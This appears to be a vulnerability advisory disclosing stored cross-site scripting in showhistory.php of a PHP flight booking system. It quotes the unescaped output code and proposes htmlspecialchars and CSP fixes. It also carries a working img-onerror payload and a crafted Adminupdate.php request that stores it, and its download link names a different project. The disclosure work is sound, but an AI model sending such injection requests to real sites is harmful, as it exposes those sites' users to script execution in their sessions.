# simple-flight-booking-XSS
Proof-of-Concept and Advisory for Simple Flight Booking System XSS

The download URL for the project is at: [https://code-projects.org/employee-profile-management-system-in-php-with-source-code/]

---

# Vulnerability Advisory & Exploit

## Affected Version

Simple Flight Ticket Booking System (PHP)

---

## Vulnerability Type

Stored Cross-Site Scripting (XSS) in /showhistory.php

---

## Technical Summary (Evidence in showhistory.php)

showhistory.php fetches paid booking history and prints database fields directly into HTML table cells without any output encoding (no htmlspecialchars() / escaping):

        while($row = mysqli_fetch_array($result)) {
          echo "<tbody><tr>";
          echo "<td>" . $row['time'] . "</td>";
          echo "<td>" . $row['FLnumber'] . "</td>";
          echo "<td>" . $row['company']." ".$row['type']. "</td>";
          echo "<td>" . $row['date'] . "</td>";
          echo "<td>" . $row['departure'] . "</td>";
          echo "<td>" . $row['d_time'] . "</td>";
          echo "<td>" . $row['arrival'] . "</td>";
          echo "<td>" . $row['a_time'] . "</td>";
          echo "<td>" . $row['classname'] . "</td>";
          echo "<td>" . $row['price'] . "</td>";
          ...
        }

## Advisory (Recommendations)

- Encode on output for every DB field rendered into HTML:
  htmlspecialchars($value, ENT_QUOTES, 'UTF-8')

- Prefer a helper, e.g. function e($s){ return htmlspecialchars($s, ENT_QUOTES, 'UTF-8'); }

- Defense-in-depth: add CSP (e.g., block inline scripts) to reduce impact if an escaping bug remains.

---

## Minimal Fix Example (safe rendering)
        
        function e($s){ return htmlspecialchars($s ?? '', ENT_QUOTES, 'UTF-8'); }
        
        echo "<td>" . e($row['company']) . " " . e($row['type']) . "</td>";
        echo "<td>" . e($row['departure']) . "</td>";
        echo "<td>" . e($row['arrival']) . "</td>";

---

## Proof-of-Concept (Exploit)

**Stored Payload** (quote-free, reliable in HTML context)

      <img src=x onerror=alert(document.domain)>

**URL-encoded**:

      %3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E

---

## Exploit Steps (local reproducible)

1）Store the payload into a flight field that appears in History

Example (write into departure for flight AA100 via the app’s update endpoint):

      GET /Adminupdate.php?flightno=AA100&airplaneid=1201&departure=%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E&dtime=18:35:00&arrival=SEA&atime=21:00:00&ec=200&ep=180&bc=5&bp=500

2）Create a paid booking for that flight

- Log in as a normal user, book AA100, then complete payment (so the row becomes paid=1 and appears in history).

3）Trigger the XSS

- Visit:

      GET /showhistory.php

- The History table renders the injected <img ... onerror=...> and the JavaScript executes.

---

## Impact

Any user who loads showhistory.php after malicious content is stored into the referenced flight/booking fields will execute attacker-controlled JavaScript in their session context (Stored XSS).
